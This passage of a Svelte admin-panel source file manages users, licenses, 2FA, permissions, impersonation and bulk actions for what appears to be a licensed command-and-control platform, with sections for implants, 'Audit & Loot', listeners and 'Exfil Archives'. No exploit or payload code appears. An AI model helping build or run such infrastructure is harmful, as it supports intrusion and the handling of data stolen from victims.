        }).bindTooltip(tip, { className: 'lmap-tip' }).addTo(loginLayer)
      }
    }
  }

  $: if (leafletMap) { mapShowSessions; mapShowLogins; mapOsFilter; sessionGeo; loginGeo; updateMapMarkers() }

$: _onMonitorSection(adminSection)

function _onMonitorSection(sec) {
  if (sec === 'monitor') {
    if (metricsInterval) clearInterval(metricsInterval)
    loadFullMetrics()
    loadServerLogs()
    loadDrainStatus()
    loadAlertThresholds()
    loadWebhooks()
    metricsInterval = setInterval(() => {
      if (adminSection === 'monitor') fetchNewMetrics()
    }, 500)
    if (serverLogsInterval) clearInterval(serverLogsInterval)
    serverLogsInterval = setInterval(() => {
      if (adminSection === 'monitor') loadServerLogs()
    }, 30000)
  } else {
    if (metricsInterval) {
      clearInterval(metricsInterval)
      metricsInterval = null
    }
    if (serverLogsInterval) {
      clearInterval(serverLogsInterval)
      serverLogsInterval = null
    }
  }
}

  import { tick } from 'svelte'

  async function load() {
    loading = true
    try {
      ;[users, stats] = await Promise.all([
        apiJson('/api/admin/users'),
        apiJson('/api/admin/dashboard'),
      ])
    } catch (e) { error = e.error || 'Failed to load' }
    loading = false
  }

  let statsRefreshing = false
  let health = null
  async function loadStats() {
    statsRefreshing = true
    try {
      [stats, health, spokesList] = await Promise.all([
        apiJson('/api/admin/dashboard'),
        apiJson('/api/admin/health').catch(() => null),
        apiJson('/api/spokes').catch(() => []),
      ])
    } catch {}
    statsRefreshing = false
  }

  let overviewInterval = null
  $: _onOverviewSection(adminSection)
  function _onOverviewSection(sec) {
    if (sec === 'overview') {
      if (overviewInterval) clearInterval(overviewInterval)
      overviewInterval = setInterval(loadStats, 30000)
    } else {
      if (overviewInterval) { clearInterval(overviewInterval); overviewInterval = null }
    }
  }

  async function changeTierTemplate() {
    if (!detailUser) return
    changingTier = true; tierChangeMsg = ''
    try {
      await apiJson(`/api/admin/users/${detailUser.id}/tier`, {
        method: 'PATCH',
        body: { tier: newTier || detailUser.license?.tier || 'basic', template: newTemplate }
      })
      tierChangeMsg = 'Updated'
      await openDetail(detailUser.id)
    } catch (e) { tierChangeMsg = e.error || 'Failed' }
    changingTier = false
  }

  async function loadLoginHistory(uid, limit = 50) {
    loginHistoryLoading = true
    try {
      loginHistoryFull = await apiJson(`/api/admin/users/${uid}/logins?limit=${limit}`)
      loginHistoryLimit = limit
    } catch (e) { /* non-fatal */ }
    loginHistoryLoading = false
  }

  async function load2Fa(uid) {
    twoFaLoading = true
    twoFaMsg = ''
    try {
      twoFaStatus = await apiJson(`/api/admin/users/${uid}/2fa`)
    } catch (e) { twoFaStatus = null }
    twoFaLoading = false
  }

  async function disableTotp(uid) {
    if (!await askConfirm({ title: 'Disable 2FA', message: 'Disable TOTP for this user? They will need to re-enroll on next login.', danger: true, confirmLabel: 'DISABLE' })) return
    twoFaLoading = true
    twoFaMsg = ''
    try {
      await apiJson(`/api/admin/users/${uid}/2fa`, { method: 'DELETE' })
      twoFaMsg = 'TOTP disabled — tokens revoked'
      await load2Fa(uid)
    } catch (e) { twoFaMsg = e.error || 'Failed' }
    twoFaLoading = false
  }

  async function setRequireTotp(uid, require) {
    twoFaLoading = true
    twoFaMsg = ''
    try {
      await apiJson(`/api/admin/users/${uid}/2fa/force`, { method: 'POST', body: { require } })
      twoFaMsg = require ? 'TOTP required — tokens revoked, user must enroll on next login' : 'TOTP requirement cleared'
      await load2Fa(uid)
    } catch (e) { twoFaMsg = e.error || 'Failed' }
    twoFaLoading = false
  }

  async function addTag(uid) {
    const tag = tagInput.trim()
    if (!tag) return
    tagAdding = true
    try {
      const r = await apiJson(`/api/admin/users/${uid}/tags`, { method: 'POST', body: { tag } })
      detailUser = { ...detailUser, tags: r.tags }
      users = users.map(u => u.id === uid ? { ...u, tags: r.tags } : u)
      tagInput = ''
    } catch (e) { /* silent */ }
    tagAdding = false
  }

  async function removeTag(uid, tag) {
    try {
      const r = await apiJson(`/api/admin/users/${uid}/tags/${encodeURIComponent(tag)}`, { method: 'DELETE' })
      detailUser = { ...detailUser, tags: r.tags }
      users = users.map(u => u.id === uid ? { ...u, tags: r.tags } : u)
    } catch (e) { /* silent */ }
  }

  async function openDetail(uid) {
    if (detailUser?.id !== uid) {
      statusMsg = ''
      detailGrantExpanded = false
      detailGrantMsg = ''
      loginHistoryFull = []
      loginHistoryLimit = 50
      twoFaStatus = null
      twoFaMsg = ''
      tagInput = ''
    }
    detailLoading = true
    permMsg = ''
    noteText = ''
    activityLimit = 20
    try {
      const [detail, defaults] = await Promise.all([
        apiJson(`/api/admin/users/${uid}`),
        permDefaults ? Promise.resolve(permDefaults) : apiJson('/api/admin/permissions/defaults'),
      ])
      detailUser = detail
      permDefaults = defaults
      initPermEdit(detail)
      loadLoginHistory(uid, 50)
      load2Fa(uid)
    } catch (e) { actionMsg = e.error || 'Failed to load user' }
    detailLoading = false
  }

  function closeDetail() {
    detailUser = null
    permEdit = null
    permDirty = false
    permMsg = ''
    setPasswordExpanded = false
    setPasswordValue = ''; setPasswordConfirm = ''
    setPasswordMsg = ''; setPasswordErr = ''
  }

  function initPermEdit(detail) {
    const p = JSON.parse(JSON.stringify(detail.permissions))
    permEdit = p
    permDirty = false
  }

  function modState(name) {
    if (!permEdit) return 'default'
    const blocked = permEdit.modules?.blocked || []
    const allowed = permEdit.modules?.allowed || []
    const forced = (permEdit.forced_modules || []).map(f => typeof f === 'string' ? f : f.name)
    if (blocked.includes(name)) return 'blocked'
    if (forced.includes(name)) return 'forced'
    if (allowed.length > 0 && !allowed.includes(name)) return 'blocked'
    return 'allowed'
  }

  function cycleModState(name) {
    if (!permEdit) return
    const state = modState(name)
    permEdit.modules = permEdit.modules || { allowed: [], blocked: [] }
    permEdit.forced_modules = permEdit.forced_modules || []
    const bl = permEdit.modules.blocked || []
    const al = permEdit.modules.allowed || []
    const fm = permEdit.forced_modules.filter(f => (typeof f === 'string' ? f : f.name) !== name)

    if (state === 'allowed') {
      permEdit.modules.blocked = [...bl, name]
      permEdit.modules.allowed = al.filter(m => m !== name)
      permEdit.forced_modules = fm
    } else if (state === 'blocked') {
      permEdit.modules.blocked = bl.filter(m => m !== name)
      permEdit.forced_modules = [...fm, { name }]
    } else {
      permEdit.modules.blocked = bl.filter(m => m !== name)
      permEdit.forced_modules = fm
      if (al.length > 0 && !al.includes(name)) {
        permEdit.modules.allowed = [...al, name]
      }
    }
    permEdit = { ...permEdit }
    permDirty = true; permVer++
  }

  function toggleList(arr, item) {
    const i = arr.indexOf(item)
    if (i >= 0) arr.splice(i, 1)
    else arr.push(item)
    permEdit = { ...permEdit }
    permDirty = true; permVer++
  }

  function setPermVal(key, val) {
    permEdit[key] = val
    permEdit = { ...permEdit }
    permDirty = true; permVer++
  }

  function setObfForced(key, val) {
    permEdit.forced_obfuscation = permEdit.forced_obfuscation || {}
    if (val === null) {
      delete permEdit.forced_obfuscation[key]
    } else {
      permEdit.forced_obfuscation[key] = val
    }
    permEdit = { ...permEdit }
    permDirty = true; permVer++
  }

  function obfState(key) {
    const fo = permEdit?.forced_obfuscation || {}
    if (key in fo) return fo[key] ? 'forced' : 'blocked'
    return 'default'
  }

  function cycleObf(key) {
    const st = obfState(key)
    if (st === 'default') setObfForced(key, true)
    else if (st === 'forced') setObfForced(key, false)
    else setObfForced(key, null)
  }

  function applyTemplate(key) {
    if (!permDefaults) return
    const tpl = permDefaults.templates?.[key]
    if (!tpl) return
    const base = JSON.parse(JSON.stringify(permDefaults.default))
    permEdit = deepMerge(base, tpl)
    permDirty = true; permVer++
  }

  function deepMerge(base, over) {
    const r = { ...base }
    for (const k in over) {
      if (typeof over[k] === 'object' && over[k] !== null && !Array.isArray(over[k]) && typeof r[k] === 'object' && r[k] !== null && !Array.isArray(r[k])) {
        r[k] = deepMerge(r[k], over[k])
      } else {
        r[k] = over[k]
      }
    }
    return r
  }

  async function savePerm() {
    permSaving = true
    permMsg = ''
    try {
      if (grpEditId !== null) {
        await apiJson(`/api/admin/groups/${grpEditId}`, {
          method: 'PUT', body: { permissions: permEdit }
        })
        permMsg = 'Saved'
        permDirty = false
        await loadGroups()
      } else {
        if (!detailUser || !permEdit) { permSaving = false; return }
        await apiJson(`/api/admin/users/${detailUser.id}/permissions`, {
          method: 'PUT', body: { permissions: permEdit }
        })
        permMsg = 'Saved'
        permDirty = false
        await openDetail(detailUser.id)
      }
    } catch (e) { permMsg = e.error || 'Save failed' }
    permSaving = false
  }

  async function resetPerm() {
    if (!detailUser) return
    if (!await askConfirm({ title: 'Reset Permissions', message: 'Reset to tier defaults? All custom overrides will be lost.' })) return
    permSaving = true
    permMsg = ''
    try {
      await apiJson(`/api/admin/users/${detailUser.id}/permissions`, { method: 'DELETE' })
      permMsg = 'Reset to tier defaults'
      permDirty = false
      await openDetail(detailUser.id)
    } catch (e) { permMsg = e.error || 'Reset failed' }
    permSaving = false
  }

  async function resetGrpPerm() {
    if (!grpEditId) return
    if (!await askConfirm({ title: 'Clear Group Permissions', message: 'Clear all permission overrides for this group?' })) return
    permSaving = true
    permMsg = ''
    try {
      await apiJson(`/api/admin/groups/${grpEditId}`, {
        method: 'PUT', body: { permissions: {} }
      })
      permMsg = 'Cleared'
      permDirty = false
      await loadGroups()
      initPermEdit({ permissions: {} })
    } catch (e) { permMsg = e.error || 'Reset failed' }
    permSaving = false
  }

  async function setStatus(uid, status) {
    if (statusChanging) return
    if (status === 'disabled' && !await askConfirm({ title: 'Disable Account', message: 'Disable this account? Sessions will be killed and builds revoked.', danger: true, confirmLabel: 'DISABLE' })) return
    statusChanging = true
    statusMsg = ''
    try {
      const r = await apiJson(`/api/admin/users/${uid}/status`, { method: 'POST', body: { status } })
      statusMsg = `Status set to ${r.status ?? status}` + (r.sessions_killed ? ` · ${r.sessions_killed} session(s) killed` : '') + (r.builds_revoked ? ` · ${r.builds_revoked} build(s) revoked` : '')
      await openDetail(uid)
      await load()
    } catch (e) {
      statusMsg = '✗ ' + (e.error || e.message || 'Failed')
    } finally {
      statusChanging = false
    }
  }

  async function addNote() {
    if (!detailUser || !noteText.trim()) return
    try {
      await apiJson(`/api/admin/users/${detailUser.id}/notes`, {
        method: 'POST', body: { text: noteText.trim() }
      })
      noteText = ''
      await openDetail(detailUser.id)
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function deleteNote(noteId) {
    if (!detailUser) return
    try {
      await apiJson(`/api/admin/users/${detailUser.id}/notes/${noteId}`, { method: 'DELETE' })
      await openDetail(detailUser.id)
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function extend(uid) {
    actionMsg = ''
    try {
      const r = await apiJson(`/api/admin/users/${uid}/extend`, {
        method: 'POST', body: { days: extendDays }
      })
      actionMsg = `Extended to ${new Date(r.expires_at * 1000).toLocaleDateString()}`
      if (r.activated) actionMsg += ' · account activated'
      extendUserId = null
      await load()
      if (detailUser?.id === uid) await openDetail(uid)
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function grantLicenseForUser() {
    if (detailGrantBusy || !detailUser) return
    detailGrantBusy = true
    detailGrantMsg = ''
    try {
      const r = await apiJson('/api/admin/license/create', {
        method: 'POST',
        body: { tier: detailGrantTier, days: detailGrantDays, seats: 1, username: detailUser.username }
      })
      detailGrantMsg = `License granted — expires ${new Date(r.expires_at * 1000).toLocaleDateString()}`
      detailGrantExpanded = false
      await openDetail(detailUser.id)
      await load()
    } catch (e) {
      detailGrantMsg = '✗ ' + (e.error || 'Failed')
    }
    detailGrantBusy = false
  }

  async function revoke(uid) {
    if (!await askConfirm({ title: 'Revoke License', message: "Revoke this user's license? Their implants will stop working.", danger: true, confirmLabel: 'REVOKE' })) return
    actionMsg = ''
    try {
      await apiJson(`/api/admin/users/${uid}/revoke`, { method: 'POST' })
      actionMsg = 'License revoked'
      await load()
      if (detailUser?.id === uid) await openDetail(uid)
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function revokeTokens(uid) {
    if (!await askConfirm({ title: 'Revoke Sessions', message: 'Revoke all sessions for this user? They will be logged out immediately.', danger: true, confirmLabel: 'REVOKE ALL' })) return
    try {
      await apiJson(`/api/admin/users/${uid}/revoke_tokens`, { method: 'POST' })
      actionMsg = 'All tokens revoked — user logged out'
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function impersonateUser(uid, uname) {
    if (!await askConfirm({ title: 'Impersonate User', message: `Login as "${uname}"? You will see the UI as this user sees it.`, confirmLabel: 'IMPERSONATE' })) return
    try {
      const res = await apiJson(`/api/admin/impersonate/${uid}`, { method: 'POST' })
      // The server swapped the session cookies. Only the in-memory token (for
      // WebSockets) and the target's name are kept on this side.
      sessionStorage.setItem('grevikt_impersonate_user', uname)
      sessionStorage.setItem('grevikt_impersonate_id', uid)
      authToken.set(res.access_token)
      authUser.set(res.user)
      impersonating.set({ targetUsername: uname })
      window.location.hash = '#/dashboard/build'
      window.location.reload()
    } catch (e) { actionMsg = e.error || 'Impersonation failed' }
  }

  function toggleBulkUser(uid) {
    if (bulkSelected.has(uid)) bulkSelected.delete(uid)
    else bulkSelected.add(uid)
    bulkSelected = bulkSelected
  }

  function toggleBulkAll() {
    const visible = filteredUsers.map(u => u.id)
    const allVisibleSelected = visible.every(id => bulkSelected.has(id))
    if (allVisibleSelected) {
      const next = new Set(bulkSelected)
      visible.forEach(id => next.delete(id))
      bulkSelected = next
    } else {
      bulkSelected = new Set([...bulkSelected, ...visible])
    }
  }

  async function executeBulkUsers() {
    if (!bulkSelected.size) return
    const ids = [...bulkSelected]
    const action = bulkUserAction
    const label = action === 'delete' ? 'DELETE' : action.replace(/_/g, ' ').toUpperCase()
    if (action === 'send_message') {
      if (!bulkMsgText.trim()) { actionMsg = 'Message text is required'; return }
      if (!await askConfirm({ title: 'Send Message', message: `Send message to ${ids.length} user${ids.length > 1 ? 's' : ''}?` })) return
      bulkRunning = true
      try {
        await apiJson('/api/admin/announcements', {
          method: 'POST',
          body: { message: bulkMsgText.trim(), type: bulkMsgType, target_user_ids: ids }
        })
        actionMsg = `Message sent to ${ids.length} user${ids.length > 1 ? 's' : ''}`
        bulkMsgText = ''
        bulkSelected = new Set()
      } catch (e) { actionMsg = e.error || 'Send message failed' }
      bulkRunning = false
      return
    }
    if (!await askConfirm({ title: label, message: `${label} ${ids.length} user${ids.length > 1 ? 's' : ''}?`, danger: action === 'delete', confirmLabel: label })) return
    bulkRunning = true
    try {
      const body = { user_ids: ids, action }
      if (action === 'extend') body.days = bulkExtendDays
      if (action === 'change_tier') body.tier = bulkTier
      const r = await apiJson('/api/admin/users/bulk', { method: 'POST', body })
      const ok = r.results.filter(x => x.ok).length
      const fail = r.results.filter(x => !x.ok).length
      actionMsg = `Bulk ${action}: ${ok} succeeded, ${fail} failed`
      bulkSelected = new Set()
      await load()
    } catch (e) { actionMsg = e.error || 'Bulk action failed' }
    bulkRunning = false
  }

  async function deleteUser(uid, uname) {
    if (!await askConfirm({ title: 'Delete User', message: `Delete user "${uname}"? This cannot be undone.`, danger: true, confirmLabel: 'DELETE' })) return
    try {
      await apiJson(`/api/admin/users/${uid}`, { method: 'DELETE' })
      actionMsg = `Deleted ${uname}`
      if (detailUser?.id === uid) closeDetail()
      await load()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function setRole(uid, role) {
    try {
      await apiJson(`/api/admin/users/${uid}/role`, {
        method: 'POST', body: { role }
      })
      await load()
      if (detailUser?.id === uid) await openDetail(uid)
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function createLicense() {
    licCreating = true
    licGeneratedKey = ''
    actionMsg = ''
    try {
      const body = {
        tier: licTier,
        template: licTemplate,
        days: licDays,
        seats: licSeats,
      }
      if (licDiscordId.trim()) body.discord_id = licDiscordId.trim()
      if (licDiscordUsername.trim()) body.discord_username = licDiscordUsername.trim()
      if (licUsername.trim()) body.username = licUsername.trim()

      const r = await apiJson('/api/admin/license/create', { method: 'POST', body })
      licGeneratedKey = r.license_key
      actionMsg = `License created for ${r.payload?.org || 'customer'} — expires ${new Date(r.expires_at * 1000).toLocaleDateString()}`
      await load()
    } catch (e) { actionMsg = e.error || 'Failed to create license' }
    licCreating = false
  }

  async function createUser() {
    userCreating = true
    actionMsg = ''
    try {
      const body = {
        username: newUsername.trim(),
        password: newPassword,
        role: newRole,
      }
      if (newDiscordId.trim()) body.discord_id = newDiscordId.trim()

      await apiJson('/api/admin/users/create', { method: 'POST', body })
      actionMsg = `User "${newUsername}" created`
      newUsername = ''; newPassword = ''; newDiscordId = ''; newRole = 'user'
      await load()
    } catch (e) { actionMsg = e.error || 'Failed to create user' }
    userCreating = false
  }

  function copyKey() {
    navigator.clipboard.writeText(licGeneratedKey)
    actionMsg = 'License key copied to clipboard'
  }

  function fmtDate(ts) {
    return ts ? new Date(ts * 1000).toLocaleDateString() : '—'
  }

  function fmtDateFull(ts) {
    return ts ? new Date(ts * 1000).toLocaleString() : '—'
  }

  function fmtBytes(b) {
    if (!b || b === 0) return '0 B'
    const u = ['B', 'KB', 'MB', 'GB']
    const i = Math.min(Math.floor(Math.log(b) / Math.log(1024)), u.length - 1)
    return (b / Math.pow(1024, i)).toFixed(i > 0 ? 1 : 0) + ' ' + u[i]
  }

  function parseDevice(ua) {
    if (!ua) return '—'
    if (/Android/i.test(ua)) return 'Android'
    if (/iPhone|iPad|iPod/i.test(ua)) return 'iOS'
    if (/Windows NT/i.test(ua)) return 'Windows'
    if (/Macintosh/i.test(ua)) return 'macOS'
    if (/Linux/i.test(ua)) return 'Linux'
    return ua.substring(0, 24)
  }

  function mostCommonIp(logins) {
    const counts = {}
    for (const l of logins) { if (l.ip) counts[l.ip] = (counts[l.ip] || 0) + 1 }
    return Object.entries(counts).sort((a, b) => b[1] - a[1])[0]?.[0] || null
  }

  async function executeKillAll() {
    if (!killPassword) return
    killExecuting = true
    killResult = null
    try {
      const r = await apiJson('/api/admin/emergency/kill_all', {
        method: 'POST', body: { mode: killMode, password: killPassword }
      })
      killResult = r
      killPassword = ''
      await load()
    } catch (e) {
      killResult = { error: e.error || 'Failed' }
    }
    killExecuting = false
  }

  function closeKill() {
    killOpen = false
    killPassword = ''
    killResult = null
    killMode = 'drop'
  }
</script>

<div class="admin-layout">

  <!-- ── Sidebar ── -->
  <nav class="admin-nav">
    <div class="admin-nav-brand">ADMIN</div>

    {#if stats}
    <div class="admin-nav-stats">
      <div class="admin-nav-stat"><strong>{stats.users?.total ?? 0}</strong><span>users</span></div>
      <div class="admin-nav-stat"><strong>{stats.sessions?.active ?? 0}</strong><span>online</span></div>
      <div class="admin-nav-stat"><strong>{stats.builds?.total ?? 0}</strong><span>builds</span></div>
    </div>
    {/if}

    <span class="nav-group-label">General</span>
    <button class="admin-nav-btn" class:active={adminSection==='overview'} on:click={() => setSection('overview')}>
      Overview
    </button>
    <span class="nav-group-label">Users</span>
    <button class="admin-nav-btn" class:active={adminSection==='users'} on:click={() => setSection('users')}>
      Users
      {#if userSearchQ.trim() || tagFilter.trim()}<span class="nav-filter-dot" title="Filter active">●</span>{/if}
    </button>
    <button class="admin-nav-btn" class:active={adminSection==='tiers'} on:click={() => setSection('tiers')}>
      Tiers
    </button>

    <span class="nav-group-label">Operations</span>
    <button class="admin-nav-btn" class:active={adminSection==='audit'} on:click={() => setSection('audit')}>
      Audit & Loot
      {#if liveUnread > 0}<span class="live-unread-badge">{liveUnread > 99 ? '99+' : liveUnread}</span>{/if}
    </button>
    <button class="admin-nav-btn" class:active={adminSection==='buildpolicy'} on:click={() => setSection('buildpolicy')}>
      Build & Infra
    </button>

    <span class="nav-group-label">System</span>
    <button class="admin-nav-btn" class:active={adminSection==='monitor'} on:click={() => setSection('monitor')}>
      Monitor
    </button>
    <button class="admin-nav-btn" class:active={adminSection==='backups'} on:click={() => setSection('backups')}>
      Backups
    </button>
    <button class="admin-nav-btn" class:active={adminSection==='spokes'} on:click={() => { setSection('spokes'); loadSpokes() }}>
      Spokes
    </button>
    <button class="admin-nav-btn" class:active={adminSection==='serverconfig'} on:click={() => setSection('serverconfig')}>
      Server Config
    </button>
    <button class="admin-nav-btn" class:active={adminSection==='archives'} on:click={() => { setSection('archives'); loadAdminArchives() }}>
      Exfil Archives
    </button>

    {#if actionMsg}
    <div class="nav-action-msg">{actionMsg}</div>
    {/if}
    {#if error}
    <div class="nav-error-msg">{error}</div>
    {/if}
  </nav>

  <!-- ── Main content ── -->
  <div class="admin-main">

  {#if serverConfig.maintenance_mode}
  <div class="maint-banner">MAINTENANCE MODE ACTIVE — non-admin access is blocked{serverConfig.maintenance_message ? ` · "${serverConfig.maintenance_message}"` : ''}</div>
  {/if}

  <!-- ═══════════════ OVERVIEW ═══════════════ -->
  {#if adminSection === 'overview'}
  <AdminOverview {HEATMAP_DAYS_LABELS} {actionMsg} {activityFeed} bind:activityFilter {activityLoading} bind:activityTypeFilter {canAdmin} {closeKill} {drawHeatmap} {executeKillAll} {fmtBytes} {fmtDateFull} {health} bind:heatmapCanvas bind:heatmapDays bind:heatmapDrillDow bind:heatmapDrillHour {heatmapDrillLoading} bind:heatmapDrillResults {heatmapGrid} {heatmapLoading} bind:heatmapUserId {killExecuting} bind:killMode bind:killOpen bind:killPassword {killResult} {loadActivity} {loadCmdHistory} {loadHeatmap} {loadStats} {loading} {onHeatmapClick} {openDetail} {quickActionMsg} {quickBackup} {revoke} {setSection} {spokesList} {stats} {statsRefreshing} {users}  />
  {/if}
  <!-- ═══════════════ AUDIT ═══════════════ -->
  {#if adminSection === 'audit'}
  <AdminAudit {activityFeed} {archiveNow} {archiveNowRunning} {askConfirm} bind:auditActionFilter {auditAnomalyMap} bind:auditAnomalyOnly {auditArchives} {auditArchivesLoading} bind:auditIpFilter {auditLoading} bind:auditPresetNameInput bind:auditPresetSaving {auditPresets} bind:auditQuery bind:auditResults bind:auditSearched bind:auditSince bind:auditUntil bind:auditUserFilter {bulkLootDelete} {deleteArchive} {deleteAuditPreset} {deleteLootFile} {displayedAuditResults} {downloadArchive} {exportAudit} {exportAuditCef} {fmtBytes} {fmtDateFull} {loadAuditArchives} {loadAuditPreset} {loadLoot} {loading} {lootBulkRunning} {lootData} bind:lootFilter {lootLoading} bind:lootSelected bind:lootTypeFilter {openDetail} {retentionRunning} {runRetentionNow} {saveAuditPreset} {searchAudit} {users}   />
  {/if}
  <!-- ═══════════════ INFRA ═══════════════ -->
  {#if adminSection === 'buildpolicy'}
  <AdminBuildPolicy {BP_FIELDS} {BP_OPS} {BP_TIERS} bind:actionMsg {addCampaignMember} {adminSessionsList} {adminSessionsLoading} {allBuilds} {allCampaigns} {allGates} {allListeners} {askConfirm} {bpTab} bind:brNewAction bind:brNewConds bind:brNewMsg bind:brNewName bind:brNewTiers {brSaving} {brTestResults} {buildRules} {buildRulesLoading} {buildsAllPageSelected} {buildsAllSelected} {buildsBulkRunning} bind:buildsFilter {buildsLoading} bind:buildsModuleFilter bind:buildsObfuscFilter bind:buildsOsFilter bind:buildsPage {buildsPageCount} {buildsPageSize} bind:buildsSelected bind:buildsTokenFilter bind:buildsTransportFilter bind:bulkAction {bulkBuildsAction} bind:bulkCampaignId bind:bulkCommand bind:bulkConfirm {bulkExecuting} bind:bulkReassignUser {bulkResult} {bulkSelectedSessions} {bulkSessions} bind:bulkTargetMode bind:bulkTargetUser bind:campaignAddRole bind:campaignAddUser {campaignExpanded} {campaignStats} {campaignStatsLoading} {campaignsLoading} {canOperate} {capabilityModules} {deleteBuild} {deleteBuildRule} bind:error {executeBulk} {expandCampaign} bind:expandedBuild {expandedGate} {exportCampaignReport} {fmtBytes} {fmtDateFull} {gateDetail} {gateDetailLoading} {gatesLoading} bind:glDiv {killGate} {listenersLoading} {loadAdminSessions} {loadBuildRules} {loadBuilds} {loadBulkSessions} {loadCampaigns} {loadGateDetail} {loadGates} {loadListeners} {loadLoginGeo} bind:loginGeo bind:loginGeoCountry bind:loginGeoSince bind:loginGeoUntil bind:loginGeoUserId bind:mapDiv bind:mapOsFilter bind:mapShowLogins bind:mapShowSessions {pagedBuilds} {refreshMap} {removeCampaignMember} {revoke} {revokeBuildToken} {revokeGate} {saveBuildRule} bind:sessionGeo {setCampaignStatus} bind:sfCountry bind:sfOnline bind:sfOs bind:sfQ bind:sfTakenOver bind:sfTransport bind:sfUserId {startListener} {stats} {stopListener} {switchBpTab} {testBuildRule} {toggleBuildRule} {toggleBulkSession} {updateMapMarkers} {users}  />
  {/if}
  <!-- ═══════════════ MONITOR ═══════════════ -->
  {#if adminSection === 'monitor'}
  <AdminMonitor {AT_METRICS} {_logKey} bind:_metricsData bind:actionMsg {alertThresholds} {askConfirm} bind:atLabel {atLoading} {atMsg} {clearViewedLogs} bind:cpuCanvas {createAlertThreshold} {deleteAlertThreshold} {drawAllMetrics} {error} {fmtBytes} {fmtThresholdVal} bind:hasMetrics bind:latestMetrics {loadAlertThresholds} {loadFullMetrics} {loadMetrics} {loadServerLogs} {metricsLoading} bind:metricsRange {msfActionMsg} {msfAdminPassSet} {msfCfgMsg} {msfCheckUpdate} bind:msfConfigPass bind:msfConfigPath {msfUpdate} {msfUpdateAvailable} {msfUpdating} bind:reqThreshold {restartServer} bind:sampleCount {saveMsfConfig} {serverDrainLoading} {serverDrainMsg} {serverDraining} bind:serverLogs bind:serverLogsLevel {serverLogsLoading} {serverLogsViewed} {serverRestartMsg} {serverRestarting} {serverStopMsg} {serverStopping} {stopServer} {toggleAlertThreshold} {toggleDrain} {webhooks}  bind:atDurationS bind:atMetric bind:atOperator bind:atValue bind:atWebhookId bind:dbCanvas bind:diskCanvas bind:netCanvas bind:reqCanvas bind:wsCanvas  />
  {/if}
  <!-- ═══════════════ SETTINGS ═══════════════ -->
  {#if adminSection === 'tiers'}
  <AdminTiers {groups} {revoke} {stats} {users} />
  {/if}

  {#if adminSection === 'serverconfig'}
  <AdminServerConfig {ALL_ARCH} {ALL_FORMATS} {ALL_MODULES} {ALL_OS} {ALL_TRANSPORTS} {AR_OPERATORS} {FEATURE_FLAGS} {OBFUSC_KEYS} {WEBHOOK_EVENTS} bind:actionMsg {addGroupMember} {alertRules} {alertRulesLoading} {allAnnouncements} {allInvites} bind:annMessage bind:annType {announcementsLoading} {applyTemplate} bind:arConditionEnabled bind:arEventType bind:arField bind:arName bind:arOperator {arTestResults} bind:arValue bind:arWebhookId {askConfirm} {bulkInvitesAction} {canAdmin} {copyInviteUrl} {createAlertRule} {createAnnouncement} {createGroup} {createInvite} {createIpRule} {createWebhook} {cycleModState} {cycleObf} {deleteAlertRule} {deleteGroup} {deleteInvite} {deleteIpRule} {deleteWebhook} {disableMaintenance} {dismissAnnouncement} {emailAnnouncement} {fmtDateFull} {groups} {groupsLoading} bind:grpAddUserId bind:grpDesc bind:grpEditId bind:grpExpandedId bind:grpName {initPermEdit} bind:invCode bind:invExpiresDays bind:invMaxUses bind:invRole bind:invTemplate bind:invTier {invitesBulkRunning} {invitesLoading} bind:invitesSelected bind:ipRuleNote bind:ipRulePattern bind:ipRuleScope bind:ipRuleType bind:ipRuleUserId {ipRules} {ipRulesLoading} {loadAlertRules} {loadAnnouncements} {loadGroups} {loadInvites} {loadIpRules} {loadServerConfig} {loadWebhookLog} {loadWebhooks} {loading} bind:maintModalOpen bind:maintNewMsg {maintSaving} {modState} {obfState} bind:permDirty bind:permEdit bind:permMsg {permSaving} bind:permVer bind:portInput {pwPolicy} {pwPolicyLoading} {removeGroupMember} {resetGrpPerm} {revoke} {revokeInvite} {saveMaintenanceMsg} {savePerm} {savePwPolicy} {saveServerConfig} {sendSmtpTest} {serverConfig} {serverConfigLoading} {setPermVal} {smtpTestMsg} bind:smtpTestTo {smtpTesting} {testAlertRule} {testWebhook} {toggleAlertRule} {toggleList} {toggleWebhook} {toggleWhLog} {users} {webhooks} {webhooksLoading} bind:whDiscordUrl bind:whEvents bind:whHttpHeaders bind:whHttpSecret bind:whHttpUrl {whLogs} {whLogsOpen} bind:whTgChatId bind:whTgToken bind:whType  />
  {/if}

  <!-- Exfil Archives -->
  {#if adminSection === 'archives'}
  <AdminArchives {adminArchiveUser} {adminArchives} {adminArchivesLoading} {downloadExfilArchive} {loadAdminArchives} bind:selectedUserForArchive {users}   />
  {/if}

  <!-- Backups -->

  <!-- API Keys -->
  {#if adminSection === 'serverconfig'}
  <div class="section">
    <div class="activity-header">
      <h3 class="section-title">API KEYS ({allApiKeys.filter(k => !k.revoked).length} active)</h3>
      <button class="btn-refresh" on:click={loadApiKeys}>REFRESH</button>
    </div>

    <!-- Create form -->
    <div class="ak-create">
      <div class="ak-create-row">
        <div class="inv-field">
          <span class="bulk-label">USER</span>
          <select class="bulk-select" bind:value={akUserId}>
            <option value="">— select user —</option>
            {#each users as u}
              <option value={u.id}>{u.username}</option>
            {/each}
          </select>
        </div>
        <div class="inv-field" style="flex:1">
          <span class="bulk-label">KEY NAME</span>
          <input type="text" class="bulk-input" bind:value={akName} placeholder="e.g. CI integration" maxlength="64" />
        </div>
        <div class="inv-field">
          <span class="bulk-label">EXPIRES (days, 0=never)</span>
          <input type="number" class="bulk-input" bind:value={akExpiresDays} placeholder="never" min="0" style="width:70px" />
        </div>
        <button class="tbtn" on:click={createAdminApiKey} disabled={akCreating || !akUserId || !akName.trim()}>
          {akCreating ? 'CREATING…' : 'CREATE'}
        </button>
      </div>
      <div class="ak-scopes-row">
        <span class="bulk-label">SCOPES (empty = all)</span>
        {#each AK_SCOPES as s}
          <label class="ak-scope-cb">
            <input type="checkbox" checked={akScopes.includes(s)}
              on:change={(e) => { if (e.target.checked) akScopes = [...akScopes, s]; else akScopes = akScopes.filter(x => x !== s) }} />
            {s}
          </label>
        {/each}
      </div>
    </div>

    {#if akNewKey}
    <div class="ak-reveal">
      <span class="ak-reveal-label">API key created — copy it now, it will not be shown again</span>
      <div class="ak-reveal-box">
